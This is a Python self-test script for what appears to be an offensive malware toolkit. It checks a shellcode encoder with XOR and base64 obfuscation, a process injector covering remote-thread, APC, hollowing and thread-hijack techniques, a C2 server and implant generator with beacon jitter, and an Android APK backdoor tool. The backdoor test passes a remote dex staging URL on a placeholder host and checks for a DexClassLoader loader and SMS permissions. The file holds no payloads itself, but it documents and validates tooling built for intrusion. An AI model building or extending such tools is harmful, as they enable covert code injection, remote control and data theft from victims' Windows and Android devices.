#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""selftest.py — 离线自检（不联网、不执行载荷）

检查项：
  1. shellgen 的编解码可逆（六种算法全部往返）
  2. 三种输出格式（c / py / hex）产出的长度与内容正确
  3. injector 五种技术都能生成，且每个都有 main / 关键 API 调用
  4. c2gen 生成的两个文件 python 语法正确
  5. 四个脚本 --help 可执行

用法：
    python3 selftest.py

退出码：0 全过；1 有失败
"""
from __future__ import annotations

import ast
import os
import subprocess
import sys
import tempfile

ROOT = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, ROOT)

import shellgen  # noqa: E402

PASS = 0
FAIL = 0


def check(name, cond, extra=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print("PASS  " + name)
    else:
        FAIL += 1
        print("FAIL  " + name + ("  " + extra if extra else ""))


def t_codec():
    data = bytes(range(256)) * 2
    key = 0xAB
    for name, (fn, _desc) in shellgen.ENCODERS.items():
        if name == "none":
            enc = fn(data, key)
            check("编码可逆: %s" % name, enc == data)
            continue
        enc = fn(data, key)
        # 手工解回来
        if name == "xor":
            dec = bytes(b ^ key for b in enc)
        elif name == "xor2":
            k1, k2 = key, key ^ 0xFF
            dec = bytes(b ^ (k1 if i % 2 == 0 else k2) for i, b in enumerate(enc))
        elif name == "rot":
            dec = bytes((b - key) & 0xFF for b in enc)
        elif name == "revxor":
            dec = bytes(b ^ key for b in enc)[::-1]
        elif name == "b64xor":
            import base64
            dec = bytes(b ^ key for b in base64.b64decode(enc))
        else:
            dec = enc
        check("编码可逆: %-6s (密文 %d 字节)" % (name, len(enc)), dec == data)


def t_formats():
    data = bytes([0x00, 0x11, 0x22])
    c = shellgen.fmt_c(data, "x")
    check("格式 c 含数组声明", "unsigned char x[]" in c)
    check("格式 c 含长度", "x_len = 3" in c)
    py = shellgen.fmt_py(data)
    check("格式 py 可被 ast 解析", _parses(py))
    hx = shellgen.fmt_hex(data)
    check("格式 hex 正确", hx == "001122")
    check("格式 raw 原样", shellgen.fmt_raw(data) == data)


def _parses(src):
    try:
        ast.parse(src)
        return True
    except SyntaxError:
        return False


def t_injector():
    with tempfile.TemporaryDirectory() as td:
        sc = os.path.join(td, "sc.bin")
        open(sc, "wb").write(bytes(range(32)))
        for tech in ("crt", "apc", "hollowing", "hijack", "self"):
            out = os.path.join(td, tech + ".c")
            p = subprocess.run([sys.executable, os.path.join(ROOT, "injector.py"),
                                "--tech", tech, "--sc", sc, "-o", out],
                               capture_output=True, text=True)
            ok = p.returncode == 0 and os.path.exists(out)
            src = open(out, encoding="utf-8").read() if ok else ""
            check("injector 生成 %-10s" % tech,
                  ok and "int main(" in src and "VirtualAllocEx" in src or
                  (ok and tech == "self" and "VirtualAlloc(" in src),
                  (p.stderr or "")[:80])
        # embed 模式
        out = os.path.join(td, "emb.c")
        p = subprocess.run([sys.executable, os.path.join(ROOT, "injector.py"),
                            "--tech", "crt", "--sc", sc, "--embed", "-o", out],
                           capture_output=True, text=True)
        ok = p.returncode == 0 and "unsigned char sc[]" in open(out, encoding="utf-8").read()
        check("injector --embed 内嵌数组", ok, (p.stderr or "")[:80])


def t_c2gen():
    with tempfile.TemporaryDirectory() as td:
        p = subprocess.run([sys.executable, os.path.join(ROOT, "c2gen.py"),
                            "--out", td, "--port", "9999"],
                           capture_output=True, text=True)
        check("c2gen 生成成功", p.returncode == 0, (p.stderr or "")[:80])
        for fn in ("server.py", "implant.py"):
            fp = os.path.join(td, fn)
            ok = os.path.exists(fp) and _parses(open(fp, encoding="utf-8").read())
            check("c2gen %s 语法正确" % fn, ok)
        srv = open(os.path.join(td, "server.py"), encoding="utf-8").read()
        imp = open(os.path.join(td, "implant.py"), encoding="utf-8").read()
        check("c2gen 端口已注入", "9999" in srv and "9999" in imp)
        check("c2gen 路径已注入", "/api/v1/sync" in srv and "/api/v1/sync" in imp)
        check("c2gen 抖动已注入", "JITTER = [" in imp)


def t_apk():
    p = subprocess.run([sys.executable, os.path.join(ROOT, "apkbackdoor.py"),
                        "--apk", "x.apk", "--stage", "http://x/s.dex", "--perm-list"],
                       capture_output=True, text=True)
    ok = p.returncode == 0 and "INTERNET" in p.stdout and "READ_SMS" in p.stdout
    check("apkbackdoor --perm-list 输出权限清单", ok, (p.stderr or "")[:80])

    # 注入用的 smali 模板必须包含关键调用
    src = open(os.path.join(ROOT, "apkbackdoor.py"), encoding="utf-8").read()
    check("smali 模板含 Loader.start", "Lcom/stage/Loader;->start()V" in src)
    check("smali 模板含 DexClassLoader", "DexClassLoader" in src)
    check("smali 模板含 __STAGE_URL__ 占位", "__STAGE_URL__" in src)


def t_help():
    for s in ("shellgen.py", "injector.py", "c2gen.py", "apkbackdoor.py"):
        p = subprocess.run([sys.executable, os.path.join(ROOT, s), "--help"],
                           capture_output=True, text=True)
        check("%s --help" % s, p.returncode == 0, p.stderr[:80])


def main() -> int:
    print("=" * 62)
    print("离线自检")
    print("=" * 62)
    t_codec()
    t_formats()
    t_injector()
    t_c2gen()
    t_apk()
    t_help()
    print("\nSUMMARY passed=%d/%d failed=%d" % (PASS, PASS + FAIL, FAIL))
    return 0 if FAIL == 0 else 1


if __name__ == "__main__":
    raise SystemExit(main())
